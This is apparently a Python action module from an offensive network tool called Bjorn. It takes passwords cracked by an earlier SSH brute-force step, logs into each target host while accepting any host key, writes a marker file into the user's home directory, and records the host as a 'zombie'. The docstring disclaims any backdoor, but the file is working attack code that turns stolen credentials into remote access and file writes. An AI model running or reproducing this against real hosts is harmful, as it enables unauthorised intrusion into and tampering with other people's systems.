"""
zombify_ssh.py - Turn a host with working credentials into a tracked zombie.

A "zombie" in Bjorn is a host you hold credentials for. This action records it:
it drops a small marker file on the host and writes one file per host into
data/output/zombies/, which is exactly what the counter on the display counts.

Deliberately NOT a backdoor: no persistence, no tunnel, no remote control. The
marker is a timestamped line in ~/.bjorn_zombie and nothing else - it shows
whether the access still works, and it disappears with the user's home.
"""

import csv
import json
import logging
import os
from datetime import datetime

import paramiko

from logger import Logger

logger = Logger(name="zombify_ssh.py", level=logging.DEBUG)

b_class = "ZombifySSH"
b_module = "zombify_ssh"
b_status = "zombify_ssh"
b_parent = "SSHBruteforce"
b_port = 22

MARKER = "~/.bjorn_zombie"


class ZombifySSH:
    """Record hosts whose SSH credentials work."""

    def __init__(self, shared_data):
        self.shared_data = shared_data
        self.logger = logger

    def credentials_for(self, ip):
        """Return (user, password) pairs recorded for this host."""
        path = os.path.join(self.shared_data.crackedpwddir, "ssh.csv")
        pairs = []
        try:
            with open(path, newline="") as handle:
                for row in csv.DictReader(handle):
                    if (row.get("IP Address") or "").strip() == ip:
                        user = (row.get("User") or "").strip()
                        password = (row.get("Password") or "").strip()
                        if user and password:
                            pairs.append((user, password))
        except FileNotFoundError:
            self.logger.warning(f"No credential file at {path}")
        return pairs

    def already_recorded(self, record_path):
        return os.path.exists(record_path)

    def zombify(self, ip, user, password):
        """Write the marker on the host, return the remote hostname."""
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(ip, username=user, password=password, timeout=10)
        try:
            stamp = datetime.now().isoformat(timespec="seconds")
            command = (
                f'printf "%s via bjorn\\n" "{stamp}" >> {MARKER}; '
                f'hostname 2>/dev/null || uname -n'
            )
            _, stdout, _ = client.exec_command(command, timeout=10)
            return stdout.read().decode(errors="replace").strip()
        finally:
            client.close()

    def execute(self, ip, port, row, status_key):
        try:
            record_dir = self.shared_data.zombiesdir
            os.makedirs(record_dir, exist_ok=True)
            record_path = os.path.join(record_dir, f"{ip}.json")

            if self.already_recorded(record_path):
                return "success"

            pairs = self.credentials_for(ip)
            if not pairs:
                self.logger.info(f"No working credentials recorded for {ip}")
                return "failed"

            for user, password in pairs:
                try:
                    hostname = self.zombify(ip, user, password)
                except Exception as exc:
                    self.logger.error(f"Zombify failed for {ip} as {user}: {exc}")
                    continue

                record = {
                    "ip": ip,
                    "port": port,
                    "user": user,
                    "hostname": hostname,
                    "marker": MARKER,
                    "recorded": datetime.now().isoformat(timespec="seconds"),
                }
                with open(record_path, "w") as handle:
                    json.dump(record, handle, indent=2)
                self.logger.success(f"Zombie recorded: {ip} ({user}@{hostname})")
                return "success"

            return "failed"
        except Exception as exc:
            self.logger.error(f"Error during zombify of {ip}: {exc}")
            return "failed"
